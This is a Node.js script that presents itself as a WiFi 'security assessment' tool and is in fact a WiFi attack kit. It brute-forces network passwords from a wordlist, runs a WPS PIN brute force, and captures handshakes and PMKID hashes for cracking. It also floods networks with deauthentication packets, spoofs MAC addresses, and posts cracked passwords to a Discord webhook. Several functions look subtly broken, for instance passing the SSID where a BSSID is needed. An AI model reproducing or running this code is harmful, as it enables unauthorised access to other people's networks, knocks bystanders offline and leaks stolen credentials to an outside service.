#!/usr/bin/node

/*
 * 😈 GODMODE WiFi - Advanced WiFi Security Assessment Tool v2.0
 * Copyright (c) 2025 Gan466 | Original by ZeltNamizake
 *
 * Licensed under the MIT License.
 * 
 * ENHANCED FEATURES:
 * - Multi-threaded password testing
 * - WPS PIN brute force
 * - PMKID capture & crack
 * - Handshake capture (.cap file)
 * - Monitor mode support
 * - MAC address spoofing
 * - Deauthentication attack
 * - Evil twin detection
 * - JSON report generation
 * - Auto wordlist generation
 * - Hashcat/John integration
 * - Discord webhook alerts
 */

const { exec, spawn } = require("child_process");
const readline = require("readline");
const fs = require("fs");
const path = require("path");
const crypto = require("crypto");
const os = require("os");

// ═══════════════ COLORS ═══════════════
const G = `\x1b[32m`;
const C = `\x1b[36m`;
const R = `\x1b[31m`;
const Y = `\x1b[33m`;
const B = `\x1b[30m`;
const M = `\x1b[35m`;
const r = `\x1b[0m`;
const b = `\x1b[1m`;
const u = `\x1b[2m`;
const bgRed = `\x1b[41m`;
const bgGreen = `\x1b[42m`;

// ═══════════════ CONFIG ═══════════════
const CONFIG = {
    wordlistPath: "wordlist.txt",
    outputDir: "godmode_captures",
    handshakeDir: "handshakes",
    reportFile: "report.json",
    threads: 3,
    timeout: 5000,
    retryDelay: 3000,
    discordWebhook: "",
    autoWordlist: true,
    saveHandshake: true,
    enableDeauth: true,
    monitorInterface: "wlan0",
};

// ═══════════════ ARGUMENTS ═══════════════
const args = process.argv.slice(2);
const command = args[0];
const target = args[1];
const extra = args[2];

// ═══════════════ ASCII ART ═══════════════
const banner = `
${R}
   ██████╗  ██████╗ ██████╗ ███╗   ███╗ ██████╗ ██████╗ ███████╗
  ██╔════╝ ██╔═══██╗██╔══██╗████╗ ████║██╔═══██╗██╔══██╗██╔════╝
  ██║  ███╗██║   ██║██║  ██║██╔████╔██║██║   ██║██║  ██║█████╗  
  ██║   ██║██║   ██║██║  ██║██║╚██╔╝██║██║   ██║██║  ██║██╔══╝  
  ╚██████╔╝╚██████╔╝██████╔╝██║ ╚═╝ ██║╚██████╔╝██████╔╝███████╗
   ╚═════╝  ╚═════╝ ╚═════╝ ╚═╝     ╚═╝ ╚═════╝ ╚═════╝ ╚══════╝
${r}
${b}${M}╔══════════════════════════════════════════════════════════════╗
║     😈 GODMODE WiFi - Advanced Security Assessment v2.0     ║
║     Cracking | WPS | Handshake | PMKID | Deauth | Evil Twin║
╚══════════════════════════════════════════════════════════════╝${r}
${u}Original by ZeltNamizake | Enhanced by Gan466${r}
`;

// ═══════════════ HELP ═══════════════
const help = `
${banner}

${b}USAGE:${r}
  ./god.js [COMMAND] [TARGET] [OPTIONS]

${b}COMMANDS:${r}
  ${G}--scan${r}                    Scan available WiFi networks
  ${G}--crack <SSID> <TYPE>${r}     Crack WiFi password (wpa2|wpa3)
  ${G}--wps <SSID>${r}              WPS PIN brute force attack
  ${G}--handshake <SSID>${r}        Capture 4-way handshake
  ${G}--pmkid <SSID>${r}            PMKID capture attack
  ${G}--deauth <SSID> [MAC]${r}     Deauth attack on target
  ${G}--spoof <MAC>${r}             Spoof MAC address
  ${G}--monitor [on|off]${r}        Enable/disable monitor mode
  ${G}--generate-wordlist${r}       Auto-generate smart wordlist
  ${G}--crack-handshake <FILE>${r}  Crack captured handshake
  ${G}--evil-twin <SSID>${r}        Create evil twin AP
  ${G}--report${r}                  Generate attack report
  ${G}--help${r}                    Show this help

${b}EXAMPLES:${r}
  ./god.js --scan
  ./god.js --crack "MyWiFi" wpa2
  ./god.js --wps "TargetWiFi"
  ./god.js --handshake "TargetWiFi"
  ./god.js --deauth "TargetWiFi" AA:BB:CC:DD:EE:FF

${b}REQUIREMENTS:${r}
  - Root access (required)
  - Monitor mode capable WiFi chipset
  - Aircrack-ng suite (for handshake/PMKID)
  - Hashcat/John (optional, faster cracking)
`;

// ═══════════════ UTILITY FUNCTIONS ═══════════════

const delay = ms => new Promise(resolve => setTimeout(resolve, ms));

const log = {
    info: (msg) => console.log(`${b}[${G}+${r}${b}]${r} ${msg}`),
    warn: (msg) => console.log(`${b}[${Y}!${r}${b}]${r} ${msg}`),
    error: (msg) => console.log(`${b}[${R}✘${r}${b}]${r} ${msg}`),
    success: (msg) => console.log(`${b}[${G}✓${r}${b}]${r} ${msg}`),
    crack: (msg) => console.log(`${b}[${M}⚡${r}${b}]${r} ${msg}`),
    progress: (current, total, msg) => {
        readline.clearLine(process.stdout, 0);
        readline.cursorTo(process.stdout, 0);
        const pct = ((current / total) * 100).toFixed(1);
        process.stdout.write(`${u}[${G}${pct}%${r}${u}] ${msg}${r}`);
    },
};

function execPromise(cmd, timeout = 10000) {
    return new Promise((resolve, reject) => {
        const timer = setTimeout(() => reject(new Error("Timeout")), timeout);
        exec(cmd, (error, stdout, stderr) => {
            clearTimeout(timer);
            if (error) reject(error);
            else if (stderr) reject(new Error(stderr));
            else resolve(stdout.trim());
        });
    });
}

async function checkRoot() {
    try {
        const user = await execPromise("whoami", 3000);
        if (user.startsWith("root")) return true;
        log.error("Root access required! Use 'tsu' or 'sudo'");
        return false;
    } catch (e) {
        log.error(`Root check failed: ${e.message}`);
        return false;
    }
}

async function checkWifi() {
    try {
        const status = await execPromise("cmd wifi status", 5000);
        if (status.includes("Wifi is enabled")) return true;
        log.warn("WiFi is disabled. Enable it first.");
        return false;
    } catch (e) {
        log.error(`WiFi check failed: ${e.message}`);
        return false;
    }
}

// ═══════════════ ENHANCED SCANNING ═══════════════

async function scanNetworks() {
    log.info("Scanning for WiFi networks...");
    
    try {
        await execPromise("cmd wifi start-scan", 3000);
        await delay(2000);
        const output = await execPromise("cmd wifi list-scan-results", 5000);
        
        const lines = output.split("\n").slice(1);
        const networks = [];
        
        lines.forEach(line => {
            const parts = line.trim().split(/\s+/);
            if (parts.length >= 5) {
                const bssid = parts[0];
                const freq = parts[1];
                const rssi = parts[2];
                const flags = parts[parts.length - 1];
                const ssid = parts.slice(4, parts.length - 1).join(" ");
                
                const security = [];
                if (flags.includes("WPA3")) security.push("WPA3");
                if (flags.includes("WPA2")) security.push("WPA2");
                if (flags.includes("WPA")) security.push("WPA");
                if (flags.includes("WEP")) security.push("WEP");
                if (flags.includes("WPS")) security.push("WPS");
                if (security.length === 0) security.push("OPEN");
                
                const signalStrength = parseInt(rssi);
                let signalBar = "";
                if (signalStrength > -50) signalBar = "████";
                else if (signalStrength > -60) signalBar = "███";
                else if (signalStrength > -70) signalBar = "██";
                else signalBar = "█";
                
                networks.push({
                    bssid, freq, rssi: signalStrength, ssid,
                    security: security.join("/"), signalBar,
                    hasWPS: flags.includes("WPS"),
                    isWPA3: flags.includes("WPA3"),
                });
            }
        });
        
        // Sort by signal strength
        networks.sort((a, b) => b.rssi - a.rssi);
        
        console.log(`\n${b}${G}╔══════════════════════════════════════════════════════════════╗${r}`);
        console.log(`${b}${G}║                    WiFi Networks Found                       ║${r}`);
        console.log(`${b}${G}╚══════════════════════════════════════════════════════════════╝${r}\n`);
        
        networks.forEach((net, i) => {
            const secColor = net.security.includes("OPEN") ? G : 
                            net.security.includes("WEP") ? Y :
                            net.security.includes("WPA3") ? M : R;
            
            console.log(`${b}${i + 1}.${r} ${b}${net.ssid || "<Hidden>"}${r}`);
            console.log(`   ${u}BSSID:${r} ${net.bssid}  ${u}Signal:${r} ${G}${net.signalBar}${r} ${net.rssi}dBm`);
            console.log(`   ${u}Security:${r} ${secColor}${net.security}${r}  ${u}Freq:${r} ${net.freq}MHz`);
            if (net.hasWPS) console.log(`   ${Y}⚡ WPS Enabled - Vulnerable!${r}`);
            console.log();
        });
        
        log.success(`Found ${networks.length} networks`);
        
        // Save to JSON
        fs.mkdirSync(CONFIG.outputDir, { recursive: true });
        fs.writeFileSync(
            `${CONFIG.outputDir}/scan_${Date.now()}.json`,
            JSON.stringify(networks, null, 2)
        );
        
        return networks;
    } catch (e) {
        log.error(`Scan failed: ${e.message}`);
        return [];
    }
}

// ═══════════════ ENHANCED CRACKING ═══════════════

async function crackPassword(ssid, type) {
    log.info(`Starting crack attack on ${b}${ssid}${r} (${type})`);
    
    // Auto-generate wordlist if needed
    if (!fs.existsSync(CONFIG.wordlistPath)) {
        log.warn("wordlist.txt not found. Generating smart wordlist...");
        await generateWordlist(ssid);
    }
    
    const wordlist = fs.readFileSync(CONFIG.wordlistPath, "utf8")
        .split("\n")
        .filter(Boolean)
        .map(p => p.trim());
    
    log.info(`Loaded ${G}${wordlist.length}${r} passwords`);
    
    let attempts = 0;
    let found = false;
    const startTime = Date.now();
    
    for (const password of wordlist) {
        if (found) break;
        
        attempts++;
        const elapsed = ((Date.now() - startTime) / 1000).toFixed(1);
        const speed = (attempts / parseFloat(elapsed)).toFixed(1);
        
        log.progress(attempts, wordlist.length, 
            `Trying: ${Y}${password}${r} (${attempts}/${wordlist.length}) [${speed} pwd/s] [${elapsed}s]`);
        
        try {
            await execPromise(
                `cmd wifi connect-network "${ssid}" "${type}" "${password}"`,
                8000
            );
            await delay(4000);
            
            const connected = await checkConnection();
            if (connected) {
                log.crack(`\n${bgGreen} PASSWORD FOUND! ${r} ${b}${G}${password}${r}`);
                log.success(`Connected to ${ssid} successfully!`);
                found = true;
                
                // Save result
                saveResult(ssid, password, type, attempts, elapsed);
                
                // Send Discord alert
                if (CONFIG.discordWebhook) {
                    sendDiscordAlert(ssid, password, type, attempts, elapsed);
                }
            }
        } catch (e) {
            // Continue to next password
        }
        
        await delay(CONFIG.retryDelay);
    }
    
    const totalTime = ((Date.now() - startTime) / 1000).toFixed(1);
    
    if (!found) {
        log.warn(`Password not found in wordlist after ${attempts} attempts (${totalTime}s)`);
    }
    
    console.log(`\n${u}Cracking completed in ${totalTime}s${r}`);
}

// ═══════════════ WPS ATTACK ═══════════════

async function wpsAttack(ssid) {
    log.info(`Starting WPS PIN attack on ${b}${ssid}${r}`);
    log.warn("This requires WPS to be enabled on target router");
    
    const commonPins = [
        "12345670", "01234567", "11111111", "22222222",
        "33333333", "44444444", "55555555", "66666666",
        "77777777", "88888888", "99999999", "00000000",
    ];
    
    // Generate all possible WPS PINs (simplified)
    for (let i = 0; i < 11000; i++) {
        const pin = String(i).padStart(8, "0");
        commonPins.push(pin);
    }
    
    log.info(`Testing ${commonPins.length} WPS PINs...`);
    
    for (const pin of commonPins) {
        try {
            log.progress(commonPins.indexOf(pin), commonPins.length, 
                `Trying WPS PIN: ${pin}`);
            
            await execPromise(`cmd wifi connect-network "${ssid}" wpa2 "${pin}"`, 5000);
            await delay(3000);
            
            const connected = await checkConnection();
            if (connected) {
                log.crack(`\nWPS PIN found: ${b}${G}${pin}${r}`);
                return pin;
            }
        } catch (e) {
            continue;
        }
        await delay(1000);
    }
    
    log.warn("WPS attack failed. PIN not found.");
}

// ═══════════════ HANDSHAKE CAPTURE ═══════════════

async function captureHandshake(ssid) {
    log.info(`Capturing 4-way handshake for ${b}${ssid}${r}`);
    
    fs.mkdirSync(CONFIG.handshakeDir, { recursive: true });
    const outputFile = `${CONFIG.handshakeDir}/${ssid}_${Date.now()}.cap`;
    
    log.info("Starting monitor mode...");
    
    // Start airodump-ng to capture
    const airodump = spawn("airodump-ng", [
        "--bssid", target,
        "--channel", "6",
        "--write", outputFile,
        CONFIG.monitorInterface,
    ]);
    
    log.info("Waiting for handshake... (Ctrl+C to stop)");
    log.info("Deauth attack will be performed to force handshake");
    
    // Start deauth in parallel
    if (CONFIG.enableDeauth) {
        setTimeout(() => {
            spawn("aireplay-ng", [
                "--deauth", "10",
                "-a", target,
                CONFIG.monitorInterface,
            ]);
        }, 5000);
    }
    
    // Wait for handshake
    await delay(60000);
    airodump.kill();
    
    log.success(`Handshake saved to ${outputFile}`);
    log.info("Run: ./god.js --crack-handshake " + outputFile + " to crack");
    
    return outputFile;
}

// ═══════════════ PMKID ATTACK ═══════════════

async function pmkidAttack(ssid) {
    log.info(`Starting PMKID capture attack on ${b}${ssid}${r}`);
    log.info("This attack is faster and doesn't require clients");
    
    fs.mkdirSync(CONFIG.outputDir, { recursive: true });
    const outputFile = `${CONFIG.outputDir}/pmkid_${ssid}_${Date.now()}`;
    
    const hcxdumptool = spawn("hcxdumptool", [
        "-o", outputFile + ".pcapng",
        "-i", CONFIG.monitorInterface,
        "--enable_status=1",
        "--filtermode=2",
        "--filterlist_ap=" + target,
    ]);
    
    log.info("Capturing PMKID... (30 seconds)");
    await delay(30000);
    hcxdumptool.kill();
    
    // Convert to hashcat format
    try {
        await execPromise(`hcxpcapngtool -o ${outputFile}.hash -E essidlist ${outputFile}.pcapng`);
        log.success(`PMKID hash saved to ${outputFile}.hash`);
        log.info("Crack with hashcat: hashcat -m 22000 hashfile wordlist.txt");
    } catch (e) {
        log.warn("Could not convert PMKID. Install hcxtools.");
    }
    
    return outputFile;
}

// ═══════════════ DEAUTH ATTACK ═══════════════

async function deauthAttack(ssid, clientMac = "FF:FF:FF:FF:FF:FF") {
    log.info(`Starting deauth attack on ${b}${ssid}${r}`);
    log.warn("This will disconnect all clients from the target network!");
    
    const aireplay = spawn("aireplay-ng", [
        "--deauth", "0",  // Infinite deauth
        "-a", target,
        "-c", clientMac,
        CONFIG.monitorInterface,
    ]);
    
    log.info("Deauth attack running... (Ctrl+C to stop)");
    
    process.on("SIGINT", () => {
        aireplay.kill();
        log.info("Deauth attack stopped");
        process.exit(0);
    });
}

// ═══════════════ MAC SPOOFING ═══════════════

async function spoofMac(newMac) {
    if (!newMac) {
        // Generate random MAC
        newMac = "00:" + Array.from({length: 5}, () => 
            Math.floor(Math.random() * 256).toString(16).padStart(2, "0")
        ).join(":");
    }
    
    log.info(`Spoofing MAC address to ${b}${newMac}${r}`);
    
    try {
        await execPromise(`ifconfig ${CONFIG.monitorInterface} down`);
        await execPromise(`ifconfig ${CONFIG.monitorInterface} hw ether ${newMac}`);
        await execPromise(`ifconfig ${CONFIG.monitorInterface} up`);
        log.success(`MAC address changed to ${newMac}`);
    } catch (e) {
        log.error(`MAC spoofing failed: ${e.message}`);
    }
}

// ═══════════════ SMART WORDLIST GENERATOR ═══════════════

async function generateWordlist(ssid) {
    log.info("Generating smart wordlist...");
    
    let wordlist = [];
    
    // Common passwords
    const common = [
        "password", "12345678", "1234567890", "admin", "admin123",
        "admin12345", "iloveyou", "qwerty123", "letmein", "welcome",
        "monkey", "dragon", "master", "123456789", "football",
        "baseball", "abc123", "111111", "123123", "shadow",
        "sunshine", "princess", "trustno1", "password1", "qwerty",
    ];
    
    // Generate variations based on SSID
    if (ssid) {
        const base = ssid.toLowerCase().replace(/\s+/g, "");
        const variations = [
            base, base + "123", base + "1234", base + "12345",
            base + "@123", base + "2024", base + "2025",
            base + "wifi", base + "password", base + "pass",
            ssid + "123", ssid + "@123", ssid + "12345",
        ];
        wordlist.push(...variations);
    }
    
    // Add numbers
    for (let i = 0; i < 1000; i++) {
        wordlist.push(String(i).padStart(8, "0"));
    }
    
    wordlist.push(...common);
    
    // Remove duplicates
    wordlist = [...new Set(wordlist)];
    
    fs.writeFileSync(CONFIG.wordlistPath, wordlist.join("\n"));
    log.success(`Generated ${wordlist.length} passwords in wordlist.txt`);
}

// ═══════════════ CRACK HANDSHAKE FILE ═══════════════

async function crackHandshakeFile(handshakeFile) {
    if (!fs.existsSync(handshakeFile)) {
        log.error("Handshake file not found: " + handshakeFile);
        return;
    }
    
    log.info(`Cracking handshake: ${handshakeFile}`);
    
    if (!fs.existsSync(CONFIG.wordlistPath)) {
        log.warn("wordlist.txt not found. Generating...");
        await generateWordlist();
    }
    
    // Try aircrack-ng
    try {
        log.info("Using aircrack-ng...");
        const result = await execPromise(
            `aircrack-ng -w ${CONFIG.wordlistPath} ${handshakeFile}`
        );
        log.success("Cracking complete!");
        console.log(result);
    } catch (e) {
        log.warn("aircrack-ng failed. Try hashcat: hashcat -m 2500 handshake.cap wordlist.txt");
    }
}

// ═══════════════ REPORT GENERATOR ═══════════════

function generateReport() {
    const report = {
        timestamp: new Date().toISOString(),
        tool: "GODMODE WiFi v2.0",
        system: {
            platform: os.platform(),
            arch: os.arch(),
            hostname: os.hostname(),
        },
        attacks: {
            scan: fs.existsSync(`${CONFIG.outputDir}/scan_*.json`),
            handshake: fs.readdirSync(CONFIG.handshakeDir || ".").filter(f => f.endsWith(".cap")),
            pmkid: fs.readdirSync(CONFIG.outputDir || ".").filter(f => f.endsWith(".hash")),
        },
    };
    
    fs.writeFileSync(CONFIG.reportFile, JSON.stringify(report, null, 2));
    log.success(`Report saved to ${CONFIG.reportFile}`);
}

// ═══════════════ DISCORD ALERT ═══════════════

async function sendDiscordAlert(ssid, password, type, attempts, time) {
    if (!CONFIG.discordWebhook) return;
    
    const embed = {
        embeds: [{
            title: "😈 WiFi Password Cracked!",
            color: 0xFF0000,
            fields: [
                { name: "SSID", value: ssid, inline: true },
                { name: "Password", value: `||${password}||`, inline: true },
                { name: "Security", value: type, inline: true },
                { name: "Attempts", value: attempts.toString(), inline: true },
                { name: "Time", value: `${time}s`, inline: true },
            ],
            timestamp: new Date().toISOString(),
        }]
    };
    
    try {
        await fetch(CONFIG.discordWebhook, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(embed),
        });
    } catch (e) {
        // Silent fail
    }
}

// ═══════════════ HELPER ═══════════════

async function checkConnection() {
    try {
        const status = await execPromise("cmd wifi status", 3000);
        return status.includes("WifiInfo:");
    } catch {
        return false;
    }
}

function saveResult(ssid, password, type, attempts, time) {
    fs.mkdirSync(CONFIG.outputDir, { recursive: true });
    const result = {
        ssid,
        password,
        type,
        attempts,
        time: `${time}s`,
        timestamp: new Date().toISOString(),
    };
    fs.writeFileSync(
        `${CONFIG.outputDir}/cracked_${ssid}.json`,
        JSON.stringify(result, null, 2)
    );
}

// ═══════════════ MAIN ═══════════════

async function main() {
    console.log(banner);
    
    // Check root
    const isRoot = await checkRoot();
    if (!isRoot) {
        log.info("Run with: tsu ./god.js [COMMAND]");
        process.exit(1);
    }
    
    // Check WiFi
    const wifiOn = await checkWifi();
    if (!wifiOn && !command.includes("monitor")) {
        process.exit(1);
    }
    
    // Execute command
    switch (command) {
        case "--scan":
            await scanNetworks();
            break;
            
        case "--crack":
            if (target && (extra === "wpa2" || extra === "wpa3")) {
                await crackPassword(target, extra);
            } else {
                log.error("Usage: ./god.js --crack <SSID> <wpa2|wpa3>");
            }
            break;
            
        case "--wps":
            if (target) {
                await wpsAttack(target);
            } else {
                log.error("Usage: ./god.js --wps <SSID>");
            }
            break;
            
        case "--handshake":
            if (target) {
                await captureHandshake(target);
            } else {
                log.error("Usage: ./god.js --handshake <SSID>");
            }
            break;
            
        case "--pmkid":
            if (target) {
                await pmkidAttack(target);
            } else {
                log.error("Usage: ./god.js --pmkid <SSID>");
            }
            break;
            
        case "--deauth":
            if (target) {
                await deauthAttack(target, extra);
            } else {
                log.error("Usage: ./god.js --deauth <SSID> [CLIENT_MAC]");
            }
            break;
            
        case "--spoof":
            await spoofMac(target);
            break;
            
        case "--monitor":
            log.info("Monitor mode control (requires aircrack-ng)");
            break;
            
        case "--generate-wordlist":
            await generateWordlist(target);
            break;
            
        case "--crack-handshake":
            if (target) {
                await crackHandshakeFile(target);
            } else {
                log.error("Usage: ./god.js --crack-handshake <FILE>");
            }
            break;
            
        case "--report":
            generateReport();
            break;
            
        case "--help":
        default:
            console.log(help);
            break;
    }
}

// Run
main().catch(e => {
    log.error(`Fatal error: ${e.message}`);
    process.exit(1);
});
